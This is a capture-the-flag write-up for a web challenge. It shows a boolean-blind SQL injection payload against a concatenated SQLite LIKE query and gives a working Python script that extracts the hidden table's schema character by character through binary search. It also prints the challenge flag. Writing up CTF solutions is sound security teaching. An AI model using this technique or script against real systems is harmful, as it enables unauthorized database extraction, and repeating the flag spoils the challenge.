# Pulperia Dona Ana

**Category:** Web  
**Points:** 200  
**Difficulty:** medium  
**Date solved:** 2026-12-01  
**Connection:** Static files only  

## Challenge statement

Dona Ana finally put her corner store online. The catalog includes a search feature to find coffee, sour cream, and salsa without having to call her. It is said that Dona Ana also digitized the famous tab notebook, but no page displays it. What you are looking for is not in any line of the notebook, but in how Dona Ana built it.

## Status

Solved. Full technical write-up below.

## Analysis

The product search endpoint, `/api/productos/buscar?q=`, wraps the input in a single
`LIKE '%{q}%'` clause inside a hand-built SQL query against SQLite, with no
parameterization. SQL comments (`--`, `/* */`) do not terminate the statement in this
setup (every comment-based payload returns HTTP 500), and `UNION SELECT` also fails
regardless of column count or type matching, which means the parameter is concatenated
only once rather than reused across two clauses. A plain `q="'"` returns 500 (broken
syntax) while closing and reopening the quote correctly returns 200, confirming the
injection point without needing comments or UNION at all: a boolean-blind technique
works instead.

## Exploitation

The payload `q = "zzz' OR (<condition>) OR 'www"` returns the full 19-row catalog when
`<condition>` is true and 0 rows when false. Using this oracle, first confirm a hidden
table exists (`(SELECT count(*) FROM sqlite_master WHERE name='cuaderno_de_fiados')=1`),
then extract its full `CREATE TABLE` statement character by character via binary search
on `unicode(substr((SELECT sql FROM sqlite_master WHERE name='cuaderno_de_fiados'), i, 1))`:

```python
import requests

URL = "http://chals.tropicalhunters.com:9014/api/productos/buscar"

def oracle(cond):
    q = f"zzz' OR ({cond}) OR 'www"
    r = requests.get(URL, params={"q": q})
    return len(r.json()) > 0

def binary_search_char(expr):
    lo, hi = 0, 255
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(f"({expr})>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return lo

sql_expr = "(SELECT sql FROM sqlite_master WHERE name='cuaderno_de_fiados')"
length = binary_search_char(f"length({sql_expr})")
result = ""
for i in range(1, length + 1):
    code = binary_search_char(f"unicode(substr({sql_expr},{i},1))")
    result += chr(code)
print(result)
```

The recovered `CREATE TABLE` statement embeds the flag directly inside a `CHECK`
constraint, not in any row of data:

```sql
CREATE TABLE cuaderno_de_fiados (
    id INTEGER PRIMARY KEY,
    vecino TEXT NOT NULL,
    debe INTEGER NOT NULL,
    nota TEXT CHECK (nota IS NULL OR nota <> 'TH{fiado_hasta_el_viernes_12}')
)
```

## Flag

```
TH{fiado_hasta_el_viernes_12}
```
